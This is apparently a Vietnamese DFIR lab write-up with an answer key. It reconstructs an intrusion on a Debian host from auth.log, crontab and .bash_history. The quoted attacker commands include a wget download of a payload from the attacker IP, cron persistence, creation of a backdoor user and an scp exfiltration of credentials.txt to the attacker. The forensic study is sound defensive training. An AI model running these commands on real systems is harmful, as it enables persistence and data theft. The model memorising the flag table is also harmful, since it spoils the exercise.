# Buổi 8 — Linux Forensics, not a big problem

## 📋 Đề bài

### Role 
Bạn là một nhân viên mới của bộ phận Điều tra số và ứng cứu sự cố. Hôm nay, bạn được giao nhiệm vụ điều tra máy của một nạn nhân thuộc công ty Kozyybear.
Hãy sử dụng những kiến thức đã học để phân tích và điều tra nguyên nhân, hành vi xung quanh cuộc tấn công.

### Công cụ cần sử dụng 
- strings
- grep
- FTK Imager
- Một cái đầu lạnh

Lưu ý: Không sử dụng AI để tìm kiếm tự động đáp án trong quá trình làm bài. Mọi hành vi sử dụng sẽ được kiểm tra và xóa toàn bộ submit.

- Link challenge: https://drive.google.com/file/d/1TFA7CpnR8WEG0sLofh53ITuPm_7CLPqL/view?usp=sharing

- Pass giải nén: kozybear123#

### Câu hỏi

1. Máy nạn nhân sử dụng bản phân phối Linux nào?
2. Kẻ tấn công đã sử dụng phương pháp (kỹ thuật tấn công) nào để truy cập vào hệ thống?
3. Kẻ tấn công đăng nhập thành công lần đầu tiên khi nào?
4. Tài khoản người dùng nào đã bị kẻ tấn công sử dụng để đăng nhập?
5. Mật khẩu của người dùng đã bị tấn công là gì? (Không làm)
6. User ID của người dùng đó là gì?
7. Kẻ tấn công đã sử dụng hai phương pháp để duy trì quyền truy cập (persistence) trên máy nạn nhân. MITRE ATT&CK sub-technique ID của hai phương pháp đó lần lượt là gì?
8. User mới mà kẻ tấn công đã tạo mới bằng kỹ thuật đầu tiên ở Q7 là gì?
9. Đường dẫn đầy đủ đến tệp được sử dụng trong kỹ thuật persistence thứ 2 mà kẻ tấn công sử dụng là gì?
10. Kẻ tấn công đã tải xuống một tệp tin để quét hệ thống. Tên của tệp tin đó là gì?
11. Địa chỉ IP được kẻ tấn công sử dụng trong cuộc tấn công là gì?
12. Kẻ tấn công đã sử dụng một lệnh để gửi dữ liệu về máy chủ. Cung cấp lệnh đầy đủ được sử dụng?

---

## 🛠️ Writeup

> Người làm: tkienn · Nền tảng: DFIR Lab

### Kịch bản

Máy Linux của nạn nhân thuộc công ty Kozyybear. Evidence: bản thu thập UAC `uac-debian-linux-20261020061214.zip` (đề trong DESC-3.md).

**Công cụ:** strings, grep, FTK Imager

### Mục lục

- [Câu 1 — 0x01](#câu-1--0x01)
- [Câu 2 — 0x02](#câu-2--0x02)
- [Câu 3 — 0x03](#câu-3--0x03)
- [Câu 4 — 0x04](#câu-4--0x04)
- [Câu 5 — 0x05](#câu-5--0x05)
- [Câu 6 — 0x06](#câu-6--0x06)
- [Câu 7 — 0x07](#câu-7--0x07)
- [Câu 8 — 0x08](#câu-8--0x08)
- [Câu 9 — 0x09](#câu-9--0x09)
- [Câu 10 — 0x0A](#câu-10--0x0a)
- [Câu 11 — 0x0B](#câu-11--0x0b)
- [Câu 12 — 0x0C](#câu-12--0x0c)

---

### Câu 1 — 0x01

**Đề bài:** Máy nạn nhân sử dụng bản phân phối Linux nào?

![Đề bài câu 1](images/b8_q01.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `live_response/network/hostnamectl.txt`
- Artifact: `[root]/etc/debian_version`, `[root]/etc/os-release`
- Công cụ: 7-Zip/pyzipper (giải nén zip AES, mật khẩu trong đề), cat/grep

#### Cách làm

1. Giải nén bản thu thập UAC. Thư mục `live_response` chứa output lệnh chạy trên máy sống, thư mục `[root]` là bản sao file hệ thống.
2. `hostnamectl.txt`: `Operating System: Debian GNU/Linux 13 (trixie)`, hostname `debian`.
3. `/etc/debian_version` = `13.7`.

![Cách làm câu 1 (1)](images/b8_q01_solve1.png)

#### Flag

- **Flag:** `Debian`
- **Flag lấy từ đâu:** Dòng `Operating System` trong `live_response/network/hostnamectl.txt` (khớp `/etc/os-release`, `/etc/debian_version`).

---

### Câu 2 — 0x02

**Đề bài:** Kẻ tấn công đã sử dụng phương pháp (kỹ thuật tấn công) nào để truy cập vào hệ thống?

**Định dạng đáp án:** `XXXXX_XXXXX`

![Đề bài câu 2](images/b8_q02.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/log/auth.log`
- Công cụ: grep

#### Cách làm

1. `grep -c "Failed password" auth.log` → **131** lần sai mật khẩu SSH cho user `kozy` từ `192.168.220.129`, nhiều cổng nguồn song song trong vài phút (≈05:31–05:38).
2. Có cả thông báo `PAM 5 more authentication failures` / `maximum authentication attempts exceeded`. Đây là kiểu thử mật khẩu tự động (hydra…).
3. Ngay sau loạt thất bại là `Accepted password` (Q3), tức brute force thành công.

![Cách làm câu 2 (1)](images/b8_q02_solve1.png)

#### Flag

- **Flag:** `Brute_Force`
- **Flag lấy từ đâu:** Hàng loạt dòng `sshd … Failed password for kozy from 192.168.220.129` trong auth.log (MITRE T1110 – Brute Force).

---

### Câu 3 — 0x03

**Đề bài:** Kẻ tấn công đăng nhập thành công lần đầu tiên khi nào?

**Định dạng đáp án:** `YYYY-MM-DD HH:MM:SS`

![Đề bài câu 3](images/b8_q03.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/log/auth.log` (dòng 399)
- Công cụ: grep -n "Accepted"

#### Cách làm

1. `grep -n "Accepted" auth.log`. Dòng đầu tiên: `2026-10-20T05:38:03.xxxxxx-04:00 debian sshd[…]: Accepted password for kozy from 192.168.220.129 port 33050 ssh2`.
2. Timestamp trong log là giờ địa phương của máy (UTC‑4), tương đương **09:38:03 UTC**.

![Cách làm câu 3 (1)](images/b8_q03_solve1.png)

#### Flag

- **Flag:** `2026-10-20 05:38:03`
- **Flag lấy từ đâu:** Dòng `Accepted password for kozy from 192.168.220.129` đầu tiên trong auth.log.
- Nếu đề yêu cầu UTC thì đáp án là `2026-10-20 09:38:03`.

---

### Câu 4 — 0x04

**Đề bài:** Tài khoản người dùng nào đã bị kẻ tấn công sử dụng để đăng nhập?

![Đề bài câu 4](images/b8_q04.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/log/auth.log`
- Công cụ: grep

#### Cách làm

1. Toàn bộ các lần Failed/Accepted password đều nhắm vào user `kozy` (xem ảnh Q3, Q11).
2. Sau khi login, `.bash_history` của `/home/kozy` chứa toàn bộ lệnh của attacker (Q10).

![Cách làm câu 4 (1)](images/b8_q03_solve1.png)

#### Flag

- **Flag:** `kozy`
- **Flag lấy từ đâu:** `Accepted password for **kozy** from 192.168.220.129` trong auth.log.

---

### Câu 5 — 0x05

**Đề bài:** Mật khẩu của người dùng đã bị tấn công là gì? (Không làm)

![Đề bài câu 5](images/b8_q05.jpg)

#### Artifact / công cụ sử dụng

- Artifact: —
- Công cụ: —

#### Cách làm

1. Câu này **không làm** theo yêu cầu đề (DESC-3).

#### Flag

- **Flag:** `(Không làm)`
- **Flag lấy từ đâu:** —

---

### Câu 6 — 0x06

**Đề bài:** User ID của người dùng đó là gì?

![Đề bài câu 6](images/b8_q06.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/etc/passwd`
- Công cụ: grep

#### Cách làm

1. `grep ^kozy: /etc/passwd` → `kozy:x:1000:1000:…:/home/kozy:/bin/bash`. Trường thứ 3 là UID.
2. auth.log cũng ghi `pam_unix(sshd:session): session opened for user kozy(uid=1000)`.

![Cách làm câu 6 (1)](images/b8_q06_solve1.png)

#### Flag

- **Flag:** `1000`
- **Flag lấy từ đâu:** Trường UID (cột 3) của dòng `kozy` trong `/etc/passwd`.

---

### Câu 7 — 0x07

**Đề bài:** Kẻ tấn công đã sử dụng hai phương pháp để duy trì quyền truy cập (persistence) trên máy nạn nhân. MITRE ATT&CK sub-technique ID của hai phương pháp đó lần lượt là gì?

**Định dạng đáp án:** `TXXXX.XXX, TXXXX.XXX`

![Đề bài câu 7](images/b8_q07.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/log/auth.log` (sudo useradd)
- Artifact: `[root]/var/spool/cron/crontabs/kozy`
- Artifact: `/home/kozy/.bash_history`
- Công cụ: grep, cat

#### Cách làm

1. Kỹ thuật 1: `sudo useradd -m -s /bin/bash fftp` + `sudo passwd fftp` (06:08:49), tạo tài khoản local mới để quay lại → **T1136.001** Create Account: Local Account.
2. Kỹ thuật 2: `crontab -e` thêm dòng `0 * * * * /home/kozy/.clean/walk.log` (chạy mỗi giờ) → **T1053.003** Scheduled Task/Job: Cron.

![Cách làm câu 7 (1)](images/b8_q07_solve1.png)

#### Flag

- **Flag:** `T1136.001, T1053.003`
- **Flag lấy từ đâu:** auth.log (lệnh `useradd` + `new user: name=fftp`) và file crontab của kozy, map sang MITRE ATT&CK theo thứ tự thời gian thực hiện.

---

### Câu 8 — 0x08

**Đề bài:** User mới mà kẻ tấn công đã tạo mới bằng kỹ thuật đầu tiên ở Q7 là gì?

![Đề bài câu 8](images/b8_q08.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/log/auth.log`
- Artifact: `[root]/etc/passwd`
- Công cụ: grep

#### Cách làm

1. `grep useradd auth.log`: 06:08:49 `sudo … COMMAND=/usr/sbin/useradd -m -s /bin/bash fftp` → `useradd[78772]: new user: name=fftp, UID=1002, GID=1002, home=/home/fftp`.
2. `/etc/passwd` có dòng `fftp:x:1002:1002`.

![Cách làm câu 8 (1)](images/b8_q08_solve1.png)

#### Flag

- **Flag:** `fftp`
- **Flag lấy từ đâu:** Dòng `new user: name=fftp` trong auth.log.

---

### Câu 9 — 0x09

**Đề bài:** Đường dẫn đầy đủ đến tệp được sử dụng trong kỹ thuật persistence thứ 2 mà kẻ tấn công sử dụng là gì?

![Đề bài câu 9](images/b8_q09.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/spool/cron/crontabs/kozy`
- Artifact: `bodyfile/bodyfile.txt`
- Artifact: `.bash_history`
- Công cụ: cat, grep

#### Cách làm

1. File crontab của kozy chứa `0 * * * * /home/kozy/.clean/walk.log >/dev/null 2>&1`.
2. Theo `.bash_history`: attacker `wget http://192.168.220.129:9090/walk.log` → `mkdir .clean` → `mv walk.log .clean` → `sudo chmod a+x /home/kozy/.clean/walk.log` → `crontab -e`.
3. bodyfile xác nhận file tồn tại: `/home/kozy/.clean/walk.log`, quyền `-rwxrwxr-x`, ~6.4 MB.

![Cách làm câu 9 (1)](images/b8_q09_solve1.png)

#### Flag

- **Flag:** `/home/kozy/.clean/walk.log`
- **Flag lấy từ đâu:** Lệnh được cron thực thi trong `/var/spool/cron/crontabs/kozy`.

---

### Câu 10 — 0x0A

**Đề bài:** Kẻ tấn công đã tải xuống một tệp tin để quét hệ thống. Tên của tệp tin đó là gì?

![Đề bài câu 10](images/b8_q10.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/home/kozy/.bash_history`
- Công cụ: cat -n

#### Cách làm

1. Đọc `.bash_history` của kozy: dòng 3–5 `wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh`, `chmod +x linpeas.sh`, `./linpeas.sh`.
2. linPEAS là script quét/enumerate hệ thống để tìm hướng leo thang đặc quyền.

![Cách làm câu 10 (1)](images/b8_q10_solve1.png)

#### Flag

- **Flag:** `linpeas.sh`
- **Flag lấy từ đâu:** Dòng 3 trong `.bash_history` (lệnh `wget …/linpeas.sh`).

---

### Câu 11 — 0x0B

**Đề bài:** Địa chỉ IP được kẻ tấn công sử dụng trong cuộc tấn công là gì?

![Đề bài câu 11](images/b8_q11.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/var/log/auth.log`
- Artifact: `.bash_history`
- Công cụ: grep | sort | uniq -c

#### Cách làm

1. Thống kê IP nguồn trong các dòng Failed/Accepted password: chỉ có duy nhất `192.168.220.129`.
2. IP này cũng là server tải `walk.log` (`:9090`) và đích nhận `scp` (Q12).

![Cách làm câu 11 (1)](images/b8_q11_solve1.png)

![Cách làm câu 11 (2)](images/b8_q10_solve1.png)

#### Flag

- **Flag:** `192.168.220.129`
- **Flag lấy từ đâu:** Trường `from <IP>` trong auth.log (brute force + login), khớp với IP trong .bash_history.

---

### Câu 12 — 0x0C

**Đề bài:** Kẻ tấn công đã sử dụng một lệnh để gửi dữ liệu về máy chủ. Cung cấp lệnh đầy đủ được sử dụng?

![Đề bài câu 12](images/b8_q12.jpg)

#### Artifact / công cụ sử dụng

- Artifact: `[root]/home/kozy/.bash_history`
- Artifact: `bodyfile/bodyfile.txt`
- Công cụ: grep

#### Cách làm

1. `grep scp .bash_history` → dòng 20: `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/`, gửi file `credentials.txt` về máy Kali của attacker qua SSH (T1048 Exfiltration).

![Cách làm câu 12 (1)](images/b8_q12_solve1.png)

#### Flag

- **Flag:** `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/`
- **Flag lấy từ đâu:** Dòng 20 trong `/home/kozy/.bash_history`.

---

### Tổng kết

| Thời gian (log, UTC‑4, 2026-10-20) | Sự kiện | Nguồn |
|---|---|---|
| ~05:31–05:38 | SSH brute force 131 lần vào user `kozy` từ 192.168.220.129 | auth.log |
| 05:38:03 | Đăng nhập SSH thành công `kozy` (UID 1000) | auth.log |
| sau đó | `id`, `whoami`, tải + chạy `linpeas.sh` | .bash_history |
| 06:08:49 | `sudo useradd -m -s /bin/bash fftp` + `passwd fftp` (T1136.001) | auth.log |
| ~06:10 | Tải `walk.log` từ `192.168.220.129:9090`, giấu vào `~/.clean/`, `chmod a+x`, thêm cron mỗi giờ (T1053.003) | .bash_history, crontab, bodyfile |
| sau đó | `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/` (exfiltration) | .bash_history |
| 06:12 | Thu thập UAC | tên file triage |

**Bảng flag**

| Câu | Flag |
|---|---|
| 1 | `Debian` |
| 2 | `Brute_Force` |
| 3 | `2026-10-20 05:38:03` (UTC: `09:38:03`) |
| 4 | `kozy` |
| 5 | _(không làm)_ |
| 6 | `1000` |
| 7 | `T1136.001, T1053.003` |
| 8 | `fftp` |
| 9 | `/home/kozy/.clean/walk.log` |
| 10 | `linpeas.sh` |
| 11 | `192.168.220.129` |
| 12 | `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/` |
